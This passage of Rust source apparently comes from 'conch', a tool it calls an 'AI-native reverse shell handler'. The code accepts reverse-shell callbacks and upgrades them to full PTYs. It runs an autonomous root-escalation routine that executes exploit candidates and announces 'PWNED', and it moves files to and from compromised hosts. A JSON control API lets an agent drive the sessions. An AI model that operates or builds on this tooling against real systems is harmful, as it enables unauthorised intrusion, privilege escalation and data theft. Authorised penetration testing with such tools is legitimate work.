    let is_bash = |r: &crate::protocol::RunResult| !r.timed_out && !r.output.trim().is_empty();
    if let Ok(r) = session
        .run_locked(BASH_PROBE, Duration::from_millis(3000))
        .await
    {
        if is_bash(&r) {
            return false; // already a bash TTY
        }
    }
    let Some(mut rx) = session.subscribe() else {
        return false;
    };
    // `exec` replaces the shell in place; when bash is missing the command is a no-op.
    let cmd = "if command -v bash >/dev/null 2>&1; then exec bash -i; fi\n";
    if session.write_bytes(cmd.as_bytes()).await.is_err() {
        return false;
    }
    let _ = collect_idle(&mut rx, UPGRADE_SETTLE_MAX, UPGRADE_SETTLE_IDLE).await;
    match session
        .run_locked(BASH_PROBE, Duration::from_millis(3000))
        .await
    {
        Ok(r) => is_bash(&r),
        Err(_) => false,
    }
}

/// Full-TTY upgrade for Unix shells. The caller holds `cmd_lock`.
///
/// 1. If the shell already has a TTY (e.g. the payload allocated one, or a rootify recipe left a
///    root `/bin/sh` on the session's PTY), turn it into an interactive bash on that PTY when
///    bash exists, then fix `TERM` + size.
/// 2. Otherwise run the native launcher chain ([`UPGRADE_COMMAND`]).
/// 3. If the target has no launcher, upload and run the embedded static PTY helper.
///
/// Returns true when the session is a PTY afterwards.
async fn upgrade_pty(session: &Session) -> bool {
    if is_tty_now(session).await {
        let became_bash = try_bash_on_tty(session).await;
        let _ = session
            .run_locked(TERM_FIX_COMMAND, Duration::from_millis(3000))
            .await;
        mark_pty(session, became_bash).await;
        return true;
    }
    if let Some(mut rx) = session.subscribe() {
        if session
            .write_bytes(format!("{UPGRADE_COMMAND}\n").as_bytes())
            .await
            .is_ok()
        {
            let _ = collect_idle(&mut rx, UPGRADE_SETTLE_MAX, UPGRADE_SETTLE_IDLE).await;
            if is_tty_now(session).await {
                mark_pty(session, true).await;
                return true;
            }
        }
    }
    if try_helper_upgrade(session).await {
        mark_pty(session, true).await;
        return true;
    }
    false
}

/// Probe then (optionally) upgrade a freshly accepted session. Holds `cmd_lock` throughout so
/// control commands issued during setup are queued behind it instead of interleaving.
async fn setup_session(session: Arc<Session>, state: Arc<HandlerState>) {
    let _guard = session.cmd_lock.lock().await;

    let mut probe = probe_raw(&session)
        .await
        .as_deref()
        .map(parse_probe)
        .unwrap_or_default();
    if probe.os.is_empty() {
        probe.os = "unknown".into();
    }
    if probe.os == "windows" {
        let (user, host, cwd) = probe_windows_details(&session).await;
        if !user.is_empty() {
            probe.user = user;
        }
        if !host.is_empty() {
            probe.host = host;
        }
        if !cwd.is_empty() {
            probe.cwd = cwd;
        }
    }
    session.update_info(|info| {
        info.os = probe.os.clone();
        info.user = probe.user.clone();
        info.host = probe.host.clone();
        info.cwd = probe.cwd.clone();
    });

    if state.auto_upgrade && probe.os == "unix" {
        upgrade_pty(&session).await;
    }
    drop(_guard);
    if state.auto_root && probe.os == "unix" {
        // Autonomous privilege escalation: enumerate, execute the exploit candidates and try
        // to leave the session as root. Runs in the background; never blocks other sessions.
        let client = crate::client::ControlClient::new(state.control.clone());
        let sid = session.id();
        let log_dir = state.log_dir.clone();
        let session_for_root = session.clone();
        tokio::spawn(async move {
            let opts = crate::autopwn::EscalateOptions::default();
            match crate::autopwn::escalate(&client, &sid, &opts).await {
                Ok(esc) => {
                    if let Ok(text) = serde_json::to_string_pretty(&esc) {
                        let _ =
                            tokio::fs::write(log_dir.join(format!("{sid}-root.json")), text).await;
                    }
                    if esc.root && esc.session_root {
                        // The session is root now: reflect that in `conch ls` / `get_session`.
                        session_for_root.update_info(|info| {
                            info.user = "root".into();
                            if esc.root_tty {
                                info.tty = true;
                                info.shell = "pty".into();
                            }
                        });
                        // Same PWNED celebration as `conch root`, on the listener's stderr.
                        use std::io::IsTerminal;
                        let color =
                            crate::banner::pwned_color_enabled(std::io::stderr().is_terminal());
                        eprint!("{}", crate::banner::render_pwned(&sid, color));
                    }
                    match (&esc.method, esc.root) {
                        (Some(m), true) => eprintln!(
                            "[conch] auto-root {sid}: ROOT via {} [{}] `{}`{}",
                            m.title,
                            m.vector,
                            m.command,
                            if esc.session_root && esc.root_tty {
                                " — session is now root (full TTY)"
                            } else if esc.session_root {
                                " — session is now root"
                            } else {
                                ""
                            }
                        ),
                        _ => eprintln!(
                            "[conch] auto-root {sid}: not root after {} attempt(s) — see {sid}-root.json",
                            esc.attempts.len()
                        ),
                    }
                }
                Err(e) => eprintln!("[conch] auto-root {sid}: {e}"),
            }
        });
    }
}

// ---------------------------------------------------------------------------
// Handler state
// ---------------------------------------------------------------------------

struct HandlerState {
    sessions: Mutex<BTreeMap<u64, Arc<Session>>>,
    next_id: AtomicU64,
    log_dir: PathBuf,
    auto_upgrade: bool,
    auto_root: bool,
    /// Actual bound control address, used by the background auto-root task.
    control: String,
}

/// Parse a session id such as `s12` into its numeric key.
fn parse_session_key(id: &str) -> Option<u64> {
    let digits = id.trim().strip_prefix('s')?;
    if digits.is_empty() || !digits.bytes().all(|b| b.is_ascii_digit()) {
        return None;
    }
    digits.parse::<u64>().ok()
}

impl HandlerState {
    fn get(&self, id: &str) -> Option<Arc<Session>> {
        let key = parse_session_key(id)?;
        let map = lock_unpoisoned(&self.sessions);
        map.get(&key).cloned()
    }

    fn list(&self) -> Vec<SessionInfo> {
        let sessions: Vec<Arc<Session>> = {
            let map = lock_unpoisoned(&self.sessions);
            map.values().cloned().collect()
        };
        sessions.iter().map(|s| s.info()).collect()
    }

    fn remove_by_key(&self, key: u64) -> Option<Arc<Session>> {
        let mut map = lock_unpoisoned(&self.sessions);
        map.remove(&key)
    }

    fn remove_by_id(&self, id: &str) -> Option<Arc<Session>> {
        let key = parse_session_key(id)?;
        self.remove_by_key(key)
    }

    /// Turn an accepted shell socket into a session, start its reader + setup tasks.
    fn register(
        self: &Arc<Self>,
        stream: TcpStream,
        peer: SocketAddr,
        listener: String,
    ) -> Arc<Session> {
        let _ = stream.set_nodelay(true);
        let key = self.next_id.fetch_add(1, Ordering::SeqCst);
        let id = format!("s{key}");
        let peer_text = peer.to_string();
        let (read_half, write_half) = stream.into_split();

        let log_path = self.log_dir.join(format!("{id}.log"));
        let log = match std::fs::OpenOptions::new()
            .create(true)
            .append(true)
            .open(&log_path)
        {
            Ok(file) => Some(file),
            Err(e) => {
                eprintln!(
                    "[conch] warning: cannot open log file {}: {e}",
                    log_path.display()
                );
                None
            }
        };
        let now = now_unix();
        let info = SessionInfo {
            id: id.clone(),
            peer: peer_text.clone(),
            listener,
            os: "unknown".into(),
            user: String::new(),
            host: String::new(),
            cwd: String::new(),
            shell: "basic".into(),
            tty: false,
            upgraded: false,
            connected_at: now,
            last_activity: now,
            bytes_rx: 0,
            bytes_tx: 0,
            commands: 0,
        };
        let (tx, _) = broadcast::channel(BROADCAST_CAPACITY);
        let session = Arc::new(Session {
            key,
            id: id.clone(),
            inner: Mutex::new(Inner {
                info,
                transcript: Transcript::new(TRANSCRIPT_CAP),
                log,
                tx: Some(tx),
            }),
            writer: AsyncMutex::new(Some(write_half)),
            cmd_lock: AsyncMutex::new(()),
            reader: Mutex::new(None),
            setup: Mutex::new(None),
        });
        {
            let mut map = lock_unpoisoned(&self.sessions);
            map.insert(key, session.clone());
        }
        let reader = tokio::spawn(reader_loop(session.clone(), self.clone(), read_half));
        *lock_unpoisoned(&session.reader) = Some(reader);
        let setup = tokio::spawn(setup_session(session.clone(), self.clone()));
        *lock_unpoisoned(&session.setup) = Some(setup);
        println!(
            "[conch] session {id} connected from {peer_text} on {}",
            session.info().listener
        );
        session
    }

    async fn shutdown_all(&self) {
        let sessions: Vec<Arc<Session>> = {
            let map = lock_unpoisoned(&self.sessions);
            map.values().cloned().collect()
        };
        for session in sessions {
            session.shutdown().await;
        }
        lock_unpoisoned(&self.sessions).clear();
    }

    async fn handle_request(self: &Arc<Self>, req: ControlRequest) -> ControlResponse {
        match req {
            ControlRequest::Ping => ControlResponse::ok(pong(VERSION)),
            ControlRequest::List => {
                let sessions = self.list();
                let count = sessions.len();
                ControlResponse::ok(json!({ "sessions": sessions, "count": count }))
            }
            ControlRequest::Get {
                session,
                transcript_bytes,
            } => match self.get(&session) {
                Some(sess) => {
                    let cap = transcript_bytes
                        .unwrap_or(DEFAULT_GET_TRANSCRIPT_BYTES)
                        .min(TRANSCRIPT_CAP);
                    let info = sess.info();
                    let transcript = sess.transcript_tail(cap);
                    let info_value = serde_json::to_value(&info).unwrap_or(Value::Null);
                    // `data` carries the SessionInfo fields at the top level plus `transcript`,
                    // and also nests the same SessionInfo under `session` for clients that
                    // prefer `data.session.id`.
                    let mut obj = match info_value.clone() {
                        Value::Object(map) => map,
                        _ => serde_json::Map::new(),
                    };
                    obj.insert("transcript".into(), Value::String(transcript));
                    obj.insert("session".into(), info_value);
                    ControlResponse::ok(Value::Object(obj))
                }
                None => ControlResponse::err(format!("unknown session: {session}")),
            },
            ControlRequest::Run {
                session,
                command,
                timeout_ms,
            } => match self.get(&session) {
                Some(sess) => {
                    let timeout = Duration::from_millis(effective_timeout_ms(timeout_ms));
                    let _guard = sess.cmd_lock.lock().await;
                    match sess.run_locked(&command, timeout).await {
                        Ok(result) => match serde_json::to_value(&result) {
                            Ok(value) => ControlResponse::ok(value),
                            Err(e) => ControlResponse::err(format!("serialize error: {e}")),
                        },
                        Err(e) => ControlResponse::err(e),
                    }
                }
                None => ControlResponse::err(format!("unknown session: {session}")),
            },
            ControlRequest::Read { session, lines } => match self.get(&session) {
                Some(sess) => {
                    let wanted = lines.unwrap_or(DEFAULT_READ_LINES).min(MAX_READ_LINES);
                    let (text, returned) = sess.transcript_lines(wanted);
                    ControlResponse::ok(json!({
                        "session": sess.id(),
                        "lines": returned,
                        "text": text,
                        "output": text,
                        "transcript": text,
                    }))
                }
                None => ControlResponse::err(format!("unknown session: {session}")),
            },
            ControlRequest::Upload {
                session,
                local_path,
                remote_path,
            } => match self.upload(&session, &local_path, &remote_path).await {
                Ok(result) => match serde_json::to_value(&result) {
                    Ok(value) => ControlResponse::ok(value),
                    Err(e) => ControlResponse::err(format!("serialize error: {e}")),
                },
                Err(e) => ControlResponse::err(e),
            },
            ControlRequest::Download {
                session,
                remote_path,
                local_path,
            } => match self.download(&session, &remote_path, &local_path).await {
                Ok(result) => match serde_json::to_value(&result) {
                    Ok(value) => ControlResponse::ok(value),
                    Err(e) => ControlResponse::err(format!("serialize error: {e}")),
                },
                Err(e) => ControlResponse::err(e),
            },
            ControlRequest::Kill { session } => match self.remove_by_id(&session) {
                Some(sess) => {
                    sess.shutdown().await;
                    ControlResponse::ok(json!({ "session": sess.id(), "killed": true }))
                }
                None => ControlResponse::err(format!("unknown session: {session}")),
            },
            // `Attach` needs the connection itself; handled in `handle_control_conn`.
            ControlRequest::Attach { session } => {
                ControlResponse::err(format!("attach is handled per connection ({session})"))
            }
            ControlRequest::Upgrade { session } => match self.get(&session) {
                Some(sess) => {
                    let _guard = sess.cmd_lock.lock().await;
                    if sess.info().os == "windows" {
                        ControlResponse::ok(
                            json!({ "session": sess.id(), "tty": sess.info().tty, "upgraded": sess.info().upgraded, "shell": sess.info().shell, "note": "windows session: PTY upgrade is Unix-only" }),
                        )
                    } else {
                        upgrade_pty(&sess).await;
                        let info = sess.info();
                        ControlResponse::ok(json!({
                            "session": info.id, "tty": info.tty, "upgraded": info.upgraded,
                            "shell": info.shell, "user": info.user,
                        }))
                    }
                }
                None => ControlResponse::err(format!("unknown session: {session}")),
            },
            ControlRequest::Resize {
                session,
                rows,
                cols,
            } => match self.get(&session) {
                Some(sess) => {
                    let rows = rows.clamp(4, 500);
                    let cols = cols.clamp(20, 1000);
                    if !sess.info().tty {
                        ControlResponse::ok(
                            json!({ "session": sess.id(), "resized": false, "reason": "session has no PTY" }),
                        )
                    } else {
                        let _guard = sess.cmd_lock.lock().await;
                        let cmd = format!("stty rows {rows} cols {cols} 2>/dev/null; true");
                        let _ = sess.run_locked(&cmd, Duration::from_millis(4000)).await;
                        ControlResponse::ok(
                            json!({ "session": sess.id(), "resized": true, "rows": rows, "cols": cols }),
                        )
                    }
                }
                None => ControlResponse::err(format!("unknown session: {session}")),
            },
        }
    }

    /// Base64-chunked upload through the shell. Holds the session command lock throughout.
    async fn upload(
        &self,
        session_id: &str,
        local_path: &str,
        remote_path: &str,
    ) -> Result<UploadResult, String> {
        let Some(sess) = self.get(session_id) else {
            return Err(format!("unknown session: {session_id}"));
        };
        let data = tokio::fs::read(local_path)
            .await
            .map_err(|e| format!("failed to read local file {local_path}: {e}"))?;
        let _guard = sess.cmd_lock.lock().await;
        if sess.info().os == "windows" {
            return Err(
                "upload is not supported for windows sessions (a POSIX shell is required)".into(),
            );
        }
        let pty = {
            let info = sess.info();
            info.tty || info.shell == "pty"
        };
        let nonce = new_nonce();
        let tmp_b64 = format!("{remote_path}.conch-{nonce}.b64");
        let tmp_bin = format!("{remote_path}.conch-{nonce}.bin");
        let q_b64 = single_quote(&tmp_b64);
        let q_bin = single_quote(&tmp_bin);
        let q_remote = single_quote(remote_path);
        let encoded = base64::engine::general_purpose::STANDARD.encode(&data);

        // On PTY sessions the line discipline echoes every byte of the (long) upload commands,
        // and the echo of a wrapped line is many times larger than the line itself. Turn echo
        // off for the duration of the transfer and always restore it afterwards.
        if pty {
            let _ = sess
                .run_locked("stty -echo 2>/dev/null", Duration::from_millis(5000))
                .await;
        }

        let attempt: Result<Option<u64>, String> = async {
            let mut created = false;
            let mut cmd = String::new();
            let mut in_cmd = 0usize;
            for piece in encoded.as_bytes().chunks(UPLOAD_CHUNK_BYTES / 4 * 3) {
                let piece_str = std::str::from_utf8(piece)
                    .map_err(|e| format!("base64 encode error: {e}"))?;
                if in_cmd > 0 && in_cmd + piece.len() > UPLOAD_B64_PER_COMMAND {
                    let res = sess
                        .run_locked(&cmd, Duration::from_millis(UPLOAD_CMD_TIMEOUT_MS))
                        .await?;
                    if res.timed_out {
                        return Err("upload timed out while writing data to the target".into());
                    }
                    cmd.clear();
                    in_cmd = 0;
                }
                if in_cmd == 0 {
                    // First piece of a new shell command: the very first one truncates the temp
                    // file, later commands append to it.
                    let op = if created { ">>" } else { ">" };
                    cmd.push_str(&format!("printf '%s' '{piece_str}' {op} {q_b64}"));
                    created = true;
                } else {
                    cmd.push_str(&format!("; printf '%s' '{piece_str}' >> {q_b64}"));
                }
                in_cmd += piece.len();
            }
            if in_cmd > 0 {
                let res = sess
                    .run_locked(&cmd, Duration::from_millis(UPLOAD_CMD_TIMEOUT_MS))
                    .await?;
                if res.timed_out {
                    return Err("upload timed out while writing data to the target".into());
                }
            }
            if !created {
                // Empty local file: still create the remote file.
                let res = sess
                    .run_locked(
                        &format!(": > {q_b64}"),
                        Duration::from_millis(UPLOAD_CMD_TIMEOUT_MS),
                    )
                    .await?;
                if res.timed_out {
                    return Err("upload timed out while creating the remote file".into());
                }
            }
            let finalize = format!(
                "(base64 -d < {q_b64} > {q_bin} 2>/dev/null || base64 -D < {q_b64} > {q_bin} 2>/dev/null || openssl base64 -d -in {q_b64} -out {q_bin} 2>/dev/null); \
                 if [ -s {q_bin} ] || [ ! -s {q_b64} ]; then mv -f {q_bin} {q_remote}; fi; rm -f {q_b64} {q_bin}; wc -c < {q_remote} 2>/dev/null"
            );
            let res = sess
                .run_locked(&finalize, Duration::from_millis(UPLOAD_FINALIZE_TIMEOUT_MS))
                .await?;
            if res.timed_out {
                return Err("upload timed out while decoding the file on the target".into());
            }
            Ok(res
                .output
                .lines()
                .rev()
                .map(|l| l.trim())
                .find(|l| !l.is_empty())
                .and_then(|l| l.parse::<u64>().ok()))
        }
        .await;
        if pty {
            let _ = sess
                .run_locked("stty echo 2>/dev/null", Duration::from_millis(5000))
                .await;
        }
        let reported = attempt?;
        if reported != Some(data.len() as u64) {
            let got = reported
                .map(|v| v.to_string())
                .unwrap_or_else(|| "nothing".into());
            return Err(format!(
                "upload verification failed for {remote_path}: expected {} bytes, remote reported {got} (is base64 available on the target?)",
                data.len()
            ));
        }
        Ok(UploadResult {
            session: sess.id(),
            local_path: local_path.to_string(),
            remote_path: remote_path.to_string(),
            bytes: data.len() as u64,
        })
    }

    /// Capture `base64 < remote`, decode locally and write `local_path`.
    async fn download(
        &self,
        session_id: &str,
        remote_path: &str,
        local_path: &str,
    ) -> Result<DownloadResult, String> {
        let Some(sess) = self.get(session_id) else {
            return Err(format!("unknown session: {session_id}"));
        };
        let _guard = sess.cmd_lock.lock().await;
        if sess.info().os == "windows" {
            return Err(
                "download is not supported for windows sessions (a POSIX shell is required)".into(),
            );
        }
        let cmd = format!(
            "base64 < {} 2>/dev/null; echo \"__CONCH_RC__$?\"",
            single_quote(remote_path)
        );
        let res = sess
            .run_locked(&cmd, Duration::from_millis(DOWNLOAD_TIMEOUT_MS))
            .await?;
        if res.timed_out {
            return Err(format!(
                "download timed out after {DOWNLOAD_TIMEOUT_MS} ms while reading {remote_path}"
            ));
        }
        let (payload, rc) = split_rc(&res.output);
        match rc {
            Some(0) => {}
            Some(code) => {
                return Err(format!(
                    "failed to read remote file {remote_path} (base64 exit status {code})"
                ))
            }
            None => {
                return Err(format!(
                    "unexpected output while reading remote file {remote_path}"
                ))
            }
        }
        let cleaned: String = payload.chars().filter(|c| !c.is_whitespace()).collect();
        let bytes = base64::engine::general_purpose::STANDARD
            .decode(cleaned.as_bytes())
            .map_err(|e| format!("failed to decode base64 from {remote_path}: {e}"))?;
        let local = std::path::Path::new(local_path);
        if let Some(parent) = local.parent() {
            if !parent.as_os_str().is_empty() {
                tokio::fs::create_dir_all(parent)
                    .await
                    .map_err(|e| format!("failed to create directory {}: {e}", parent.display()))?;
            }
        }
        tokio::fs::write(local, &bytes)
            .await
            .map_err(|e| format!("failed to write local file {local_path}: {e}"))?;
        Ok(DownloadResult {
            session: sess.id(),
            remote_path: remote_path.to_string(),
            local_path: local_path.to_string(),
            bytes: bytes.len() as u64,
        })
    }
}

/// Background reader: transcript + log + broadcast until the shell closes the socket.
async fn reader_loop(
    session: Arc<Session>,
    state: Arc<HandlerState>,
    mut read_half: OwnedReadHalf,
) {
    let mut buf = vec![0u8; 8192];
    loop {
        match read_half.read(&mut buf).await {
            Ok(0) => break,
            Ok(n) => session.on_data(&buf[..n]),
            Err(_) => break,
        }
    }
    session.close_broadcast();
    state.remove_by_key(session.key);
    println!("[conch] session {} disconnected", session.id());
}

// ---------------------------------------------------------------------------
// Control API
// ---------------------------------------------------------------------------

/// A control connection with a small manual line buffer, so bytes that arrive after a
/// request line are not lost when the connection switches to raw `Attach` relay mode.
struct Conn {
    stream: TcpStream,
    buf: Vec<u8>,
    eof: bool,
}

impl Conn {
    fn new(stream: TcpStream) -> Self {
        Self {
            stream,
            buf: Vec::new(),
            eof: false,
        }
    }

    /// Read one newline-terminated request line (without the newline). `Ok(None)` on EOF.
    async fn read_line(&mut self) -> Result<Option<Vec<u8>>, String> {
        loop {
            if let Some(pos) = self.buf.iter().position(|&b| b == b'\n') {
                let mut line: Vec<u8> = self.buf.drain(..=pos).collect();
                line.pop();
                if line.last() == Some(&b'\r') {
                    line.pop();
                }
                return Ok(Some(line));
            }
            if self.eof {
                if self.buf.is_empty() {
                    return Ok(None);
                }
                return Ok(Some(std::mem::take(&mut self.buf)));
            }
            if self.buf.len() > MAX_CONTROL_LINE {
                return Err("request line too large".into());
            }
            let mut chunk = [0u8; 8192];
            match self.stream.read(&mut chunk).await {
                Ok(0) => self.eof = true,
                Ok(n) => {
                    self.buf.extend_from_slice(&chunk[..n]);
                    if self.buf.len() > MAX_CONTROL_LINE && !self.buf.contains(&b'\n') {
                        return Err("request line too large".into());
                    }
                }
                Err(e) => return Err(format!("control read error: {e}")),
            }
        }
    }

    async fn write_all(&mut self, data: &[u8]) -> Result<(), String> {
        self.stream
            .write_all(data)
            .await
            .map_err(|e| format!("control write error: {e}"))?;
        self.stream
            .flush()
            .await
            .map_err(|e| format!("control write error: {e}"))
    }
}

/// Serialise a response as one JSON line.
fn response_line(resp: &ControlResponse) -> Vec<u8> {
    let mut line = serde_json::to_string(resp)
        .unwrap_or_else(|_| r#"{"ok":false,"error":"response serialization failed"}"#.to_string());
    line.push('\n');
    line.into_bytes()
}

/// Serve one control connection: request lines in, one response line each, until EOF or
/// until the connection switches to `Attach` relay mode.
async fn handle_control_conn(stream: TcpStream, state: Arc<HandlerState>) {
    let _ = stream.set_nodelay(true);
    let mut conn = Conn::new(stream);
    loop {
        let line = match conn.read_line().await {
            Ok(Some(line)) => line,
            Ok(None) => break,
            Err(e) => {
                let _ = conn
                    .write_all(&response_line(&ControlResponse::err(e)))
                    .await;
                break;
            }
        };
        let request: ControlRequest = match serde_json::from_slice(&line) {
            Ok(request) => request,
            Err(e) => {
                let resp = ControlResponse::err(format!("bad request: {e}"));
                if conn.write_all(&response_line(&resp)).await.is_err() {
                    break;
                }
                continue;
            }
        };
        if let ControlRequest::Attach { session } = request {
            attach_relay(conn, &state, &session).await;
            return;
        }
        let resp = state.handle_request(request).await;
        if conn.write_all(&response_line(&resp)).await.is_err() {
            break;
        }
    }
}

/// `Attach`: acknowledge, then relay bytes raw between the control socket and the session.
/// The session keeps running when the control side detaches.
async fn attach_relay(mut conn: Conn, state: &Arc<HandlerState>, session_id: &str) {
    let Some(session) = state.get(session_id) else {
        let resp = ControlResponse::err(format!("unknown session: {session_id}"));
        let _ = conn.write_all(&response_line(&resp)).await;
        return;
    };
    // Subscribe before acknowledging so no output produced after the ack is lost.
    let Some(mut rx) = session.subscribe() else {
        let resp = ControlResponse::err("session closed");
        let _ = conn.write_all(&response_line(&resp)).await;
        return;
    };
    let ack = ControlResponse::ok(json!({ "session": session.id(), "attached": true }));
    if conn.write_all(&response_line(&ack)).await.is_err() {
        return;
    }
    // Bytes the client pipelined right after the Attach request go to the shell first.
    let leftover = std::mem::take(&mut conn.buf);
    if !leftover.is_empty() && session.write_bytes(&leftover).await.is_err() {
        return;
    }
    let mut buf = vec![0u8; 8192];
    loop {
        tokio::select! {
            read = conn.stream.read(&mut buf) => {
                match read {
                    Ok(0) | Err(_) => break,
                    Ok(n) => {
                        if session.write_bytes(&buf[..n]).await.is_err() {
                            break;
                        }
                    }
                }
            }
            msg = rx.recv() => {
                match msg {
                    Ok(chunk) => {
                        if conn.stream.write_all(&chunk).await.is_err() {
                            break;
                        }
                    }
                    Err(broadcast::error::RecvError::Lagged(_)) => continue,
                    Err(broadcast::error::RecvError::Closed) => break,
                }
            }
        }
    }
    let _ = conn.stream.shutdown().await;
}

/// Accept reverse shells on one listener until shutdown.
async fn listener_loop(
    listener: TcpListener,
    local: String,
    state: Arc<HandlerState>,
    shutdown: &mut watch::Receiver<bool>,
) {
    loop {
        tokio::select! {
            changed = shutdown.changed() => {
                if changed.is_err() || *shutdown.borrow() {
                    break;
                }
            }
            accepted = listener.accept() => {
                match accepted {
                    Ok((stream, peer)) => {
                        state.register(stream, peer, local.clone());
                    }
                    Err(e) => {
                        eprintln!("[conch] accept error on {local}: {e}");
                        tokio::time::sleep(Duration::from_millis(50)).await;
                    }
                }
            }
        }
    }
}

/// Accept control API connections until shutdown; each connection is served concurrently.
async fn control_loop(
    listener: TcpListener,
    state: Arc<HandlerState>,
    shutdown: &mut watch::Receiver<bool>,
) {
    loop {
        tokio::select! {
            changed = shutdown.changed() => {
                if changed.is_err() || *shutdown.borrow() {
                    break;
                }
            }
            accepted = listener.accept() => {
                match accepted {
                    Ok((stream, _peer)) => {
                        let state = state.clone();
                        tokio::spawn(handle_control_conn(stream, state));
                    }
                    Err(e) => {
                        eprintln!("[conch] control accept error: {e}");
                        tokio::time::sleep(Duration::from_millis(50)).await;
                    }
                }
            }
        }
    }
}

/// Resolve on Ctrl-C (and SIGTERM on Unix).
async fn wait_for_signal() {
    #[cfg(unix)]
    {
        use tokio::signal::unix::{signal, SignalKind};
        let mut terminate = signal(SignalKind::terminate()).ok();
        let mut interrupt = signal(SignalKind::interrupt()).ok();
        match (terminate.as_mut(), interrupt.as_mut()) {
            (Some(term), Some(intr)) => {
                tokio::select! {
                    _ = term.recv() => {}
                    _ = intr.recv() => {}
                    _ = tokio::signal::ctrl_c() => {}
                }
            }
            _ => {
                let _ = tokio::signal::ctrl_c().await;
            }
        }
    }
    #[cfg(not(unix))]
    {
        let _ = tokio::signal::ctrl_c().await;
    }
}

/// Run the reverse-shell listeners + control API until Ctrl-C (or SIGTERM).
///
/// Prints a short startup summary with the *actual* bound addresses (useful with port 0):
/// `[conch] listeners: <addr>[, ...] | control: <addr> | logs: <dir> | auto-upgrade: on|off`.
pub async fn run_listener(cfg: ListenConfig) -> Result<(), String> {
    let listen_addrs = if cfg.listen.is_empty() {
        vec![DEFAULT_LISTEN.to_string()]
    } else {
        cfg.listen.clone()
    };
    let raw_log_dir = if cfg.log_dir.as_os_str().is_empty() {
        PathBuf::from(DEFAULT_LOG_DIR)
    } else {
        cfg.log_dir.clone()
    };
    std::fs::create_dir_all(&raw_log_dir)
        .map_err(|e| format!("failed to create log dir {}: {e}", raw_log_dir.display()))?;
    let log_dir = std::fs::canonicalize(&raw_log_dir).unwrap_or(raw_log_dir);

    let mut shell_listeners = Vec::new();
    let mut bound_listeners = Vec::new();
    for addr in &listen_addrs {
        let listener = TcpListener::bind(addr)
            .await
            .map_err(|e| format!("failed to bind listener {addr}: {e}"))?;
        let local = listener
            .local_addr()
            .map(|a| a.to_string())
            .unwrap_or_else(|_| addr.clone());
        bound_listeners.push(local);
        shell_listeners.push(listener);
    }
    let control_listener = TcpListener::bind(&cfg.control)
        .await
        .map_err(|e| format!("failed to bind control API {}: {e}", cfg.control))?;
    let control_addr = control_listener
        .local_addr()
        .map(|a| a.to_string())
        .unwrap_or_else(|_| cfg.control.clone());

    let state = Arc::new(HandlerState {
        sessions: Mutex::new(BTreeMap::new()),
        next_id: AtomicU64::new(1),
        log_dir: log_dir.clone(),
        auto_upgrade: cfg.auto_upgrade,
        auto_root: cfg.auto_root,
        control: control_addr.clone(),
    });
    let (shutdown_tx, shutdown_rx) = watch::channel(false);

    let mut tasks: Vec<JoinHandle<()>> = Vec::new();
    for (listener, local) in shell_listeners
        .into_iter()
        .zip(bound_listeners.iter().cloned())
    {
        let state = state.clone();
        let mut rx = shutdown_rx.clone();
        tasks.push(tokio::spawn(async move {
            listener_loop(listener, local, state, &mut rx).await;
        }));
    }
    {
        let state = state.clone();
        let mut rx = shutdown_rx.clone();
        tasks.push(tokio::spawn(async move {
            control_loop(control_listener, state, &mut rx).await;
        }));
    }

    println!("[conch] conch {VERSION} — AI-native reverse shell handler");
    println!(
        "[conch] listeners: {} | control: {} | logs: {} | auto-upgrade: {}",
        bound_listeners.join(", "),
        control_addr,
        log_dir.display(),
        if cfg.auto_upgrade { "on" } else { "off" }
    );
    let _ = std::io::stdout().flush();

    let signal_tx = shutdown_tx.clone();
    let signal_task = tokio::spawn(async move {
        wait_for_signal().await;
        let _ = signal_tx.send(true);
    });

    let mut rx = shutdown_rx.clone();
    while !*rx.borrow() {
        if rx.changed().await.is_err() {
            break;
        }
    }
    signal_task.abort();
    let _ = shutdown_tx.send(true);
    for task in &tasks {
        task.abort();
    }
    state.shutdown_all().await;
    println!("[conch] shutdown complete");
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    const BEGIN: &str = "__CONCH_BEGIN_nabc0001__";
    const END: &str = "__CONCH_END_nabc0001__";

    #[test]
    fn timeout_is_clamped() {
        assert_eq!(effective_timeout_ms(None), DEFAULT_RUN_TIMEOUT_MS);
        assert_eq!(effective_timeout_ms(Some(0)), MIN_RUN_TIMEOUT_MS);
        assert_eq!(effective_timeout_ms(Some(5)), MIN_RUN_TIMEOUT_MS);
        assert_eq!(effective_timeout_ms(Some(1234)), 1234);
        assert_eq!(effective_timeout_ms(Some(u64::MAX)), MAX_RUN_TIMEOUT_MS);
    }

    #[test]
    fn quoting_handles_single_quotes() {
        assert_eq!(single_quote("/tmp/a b"), "'/tmp/a b'");
        assert_eq!(single_quote("it's"), "'it'\\''s'");
        assert_eq!(single_quote(""), "''");
    }

    #[test]
    fn capture_basic_shell_without_echo() {
        let raw = format!("{BEGIN}\nuid=0(root) gid=0(root)\n{END}\n");
        let cap = extract_capture(raw.as_bytes(), BEGIN, END);
        assert!(cap.complete);
        assert_eq!(clean_output(&cap.text), "uid=0(root) gid=0(root)");
    }

    #[test]
    fn capture_pty_echo_and_prompt_noise() {
        let raw = format!(
            "$ echo {BEGIN}; {{ id\n}}; echo {END}\r\n{BEGIN}\r\nuid=0(root)\r\n{END}\r\n$ "
        );
        let cap = extract_capture(raw.as_bytes(), BEGIN, END);
        assert!(cap.complete);
        assert_eq!(clean_output(&cap.text), "uid=0(root)");
    }

    #[test]
    fn capture_basic_shell_with_prompt_prefix() {
        let raw = format!("$ {BEGIN}\nhello\nworld\n{END}\n");
        let cap = extract_capture(raw.as_bytes(), BEGIN, END);
        assert!(cap.complete);
        assert_eq!(clean_output(&cap.text), "hello\nworld");
    }

    #[test]
    fn capture_windows_cmd_output() {
        let raw = format!(
            "echo {BEGIN} & whoami & echo {END}\r\n{BEGIN} \r\nhost\\user\r\n{END} \r\nC:\\Users\\user>"
        );
        let cap = extract_capture(raw.as_bytes(), BEGIN, END);
        assert!(cap.complete);
        assert_eq!(clean_output(&cap.text), "host\\user");
    }

    #[test]
    fn capture_ignores_echoed_command_that_ends_with_marker() {
        // PTY echo where the echoed `echo <begin>` line ends with the marker itself.
        let raw = format!("echo {BEGIN}\r\n{BEGIN}\r\nreal output\r\n{END}\r\n");
        let cap = extract_capture(raw.as_bytes(), BEGIN, END);
        assert!(cap.complete);
        assert_eq!(clean_output(&cap.text), "real output");
    }

    #[test]
    fn capture_partial_when_end_missing() {
        let raw = format!("{BEGIN}\nline1\nline2\n");
        let cap = extract_capture(raw.as_bytes(), BEGIN, END);
        assert!(!cap.complete);
